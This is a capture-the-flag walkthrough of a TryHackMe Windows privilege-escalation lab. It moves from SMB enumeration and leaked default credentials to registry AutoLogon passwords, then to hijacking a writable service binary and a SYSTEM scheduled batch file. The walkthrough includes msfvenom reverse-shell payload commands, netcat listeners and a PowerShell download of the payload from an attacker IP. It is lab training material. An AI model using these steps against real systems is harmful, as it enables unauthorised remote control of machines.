
Room link:https://tryhackme.com/room/windowsjump

We start by  scanning the target with nmap 

```
nmap -sC -A -T5 -p- <TARGET-IP>
```


![[Pasted image 20261115190854.png]] 
![[Pasted image 20261115190925.png]]

From the output we get the following information :

| Port        | Service    | What it tells us                                        |
| ----------- | ---------- | ------------------------------------------------------- |
| 135         | MSRPC      | Windows RPC endpoint mapper                             |
| 139         | NetBIOS    | Legacy Windows network sharing                          |
| 445         | SMB        | File sharing, users, shares, possible misconfigurations |
| 3389        | RDP        | Remote Desktop access                                   |
| 5985        | WinRM      | Remote PowerShell management over HTTP                  |
| 47001       | WinRM HTTP | Additional Windows remote management endpoint           |
| 49664–49678 | MSRPC      | Dynamic RPC communication ports                         |

### **Important findings**

**1. Windows build 17763**

The RDP information reports:  

Product_Version: 10.0.17763


**2. SMB signing is enabled but not required**

```
smb2-security-mode:
  3:1:1:
    Message signing enabled but not required
```

This means SMB signing is supported but not enforced.


**3. WinRM is exposed**

```
5985/tcp open http
47001/tcp open http
```

WinRM is interesting because it can provide remote PowerShell access.


**4. RDP is exposed**

Port 3389 provides another potential access route if we discover valid credentials.



We attempt to enumerate the available SMB shares using `smbclient` with the `-N` flag, which allows us to connect without providing a password

```
smbclient -L //10.48.150.225/ -N
```

![[Pasted image 20261115192335.png]]


It succeeds and  we discover 4 shares :


Sharename            Type      Comment  

---------       ----      -------  
ADMIN$                  Disk       Remote Admin  
C$                             Disk       Default share  
IPC$                          IPC        Remote IPC  
Public                       Disk       Public file share

*The SMB1 error at the bottom is not necessarily a problem. `smbclient` attempts an SMB1 connection to retrieve workgroup information, but the server does not provide that listing through SMB1. It does not invalidate the SMB2/3 enumeration results*

We proceed by enumeration the public share 

```
smbclient //10.48.150.225/Public -N
```

which is successful and we get an interractive SMB prompt :

![[Pasted image 20261115193259.png]]

listing the available contents we discover a file called welcome.txt  them use  get <filename> to download the file to our local machine.
opening the file we discover :
![[Pasted image 20261115193621.png]]

Default credentials for new employees :

Username : thmuser  
Password : Password1!  

We try to  connect  through WinRM  it accepted the connection initially but rejected command execution then we proceed to connect using RDP with is successful..

![[Pasted image 20261116104659.png]]

we find the first flag at : C:\Users\thmuser\Desktop

ESCAlating to not admin

we inspect the cmd history with 

```
cmdkey /list
```
and also powershell history with :

```
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

for  saved credentials and for command that the user may have run directly with the password.
We find no credentials

we proceed to inspect the system-wide Winlogon registry configuration with :

```
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```
we get  exposed clear-text AutoLogon credentials:

 AutoAdminLogon    REG_SZ    1
 DefaultUserName    REG_SZ    notadmin
 DefaultPassword    REG_SZ    P@ssw0rd!

![[winprivesc2.png]]

We proceed by using  the discovered credential with the runas command : is a Windows command that allows us to run a program or process under a different user's security context without having to log out of the currently logged-in account.

```
runas /user:notadmin cmd.exe
```

![[Pasted image 20261116112603.png]]

The authentication succeeds, Windows launches another Command Prompt under the notadmin user security context.

![[Pasted image 20261116112634.png]]

We get the second from C:\Users\notadmin\Desktop\


ESCALATING TO SVCADMIN

We first check the notadmin user's privilege

```
whoami /priv
```
 the account also has only standard token privilege

we proceed with service enumeration.Where we are able to indentify a custom service :

```
wmic service get name,pathname,startname
```

THMSvc             .\svcadmin                       C:\Windows\THMSVC\svc.exe  

![[Pasted image 20261116115319.png]]


We proceed by checking the service configuration

```
sc qc THMSVC
```

![[Pasted image 20261116120216.png]]

we then check on the service directory permissions

```
icacls C:\Windows\THMSVC\
```

![[Pasted image 20261116120410.png]]

From the outut  the `notadmin` account had Full Control over the directory containing a service executable that ran as `svcadmin`.

So we first backup the original service :

```
copy C:\Windows\THMSVC\svc.exe C:\Windows\THMSVC\svc.exe.bak
```
The on our local machine we create a service compatible reverse shell payload:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER-IP> LPORT=4446 -f exe-service -o svc.exe
```

the we start  a python http server on ou attacking machine :

```
python3 -m  http.server 8000
```
and a netcat listener  

```
nc -lvnp 4446
```

the on our target cmd we run :

```
powershell -Command "Invoke-WebRequest -Uri 'http://192.168.143.172:8000/svc.exe' -OutFile 'C:\Windows\THMSVC\svc.exe'"
```
to get the payload..on the target ..
we then start the service with :

```
sc start THMSvc
```
![[Pasted image 20261116122933.png]]

and we get a reverse shell  connection :

![[Pasted image 20261116123027.png]]

we find the thirs flag at C:\Users\svcadmin\Desktop>

ESCALATING TO SYSTEM

The `svcadmin` token did not expose useful impersonation

```
whoami /priv
```

We upload and run winPEAS.


![[Pasted image 20261116125056.png]]

 flagged a file ..a maintenace script under C:\Windows\Tasks

![[Pasted image 20261116130742.png]]


we check its contents and permissions 
![[Pasted image 20261116131450.png]]

Permissions showed that svcadmin could modify the file.
The writable batch file was executed by a scheduled task running as `SYSTEM`, creating the final privilege escalation opportunity.

We create a reverse shell executable payload :

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.143.172 LPORT=4444 -f exe -o shell.exe
```

![[Pasted image 20261116132436.png]]

startthe  http server ,the netcat listener and upload the reverse shell 
as we did before

we replace the  writable batch file with the  payload:

```
echo C:\Windows\Tasks\shell.exe > C:\Windows\Tasks\cleanup.bat
```

When the scheduled task executes we get the reverse shell connection back


![[Pasted image 20261116133217.png]]

the fouth flag can be found 


in the root directory of the C drive











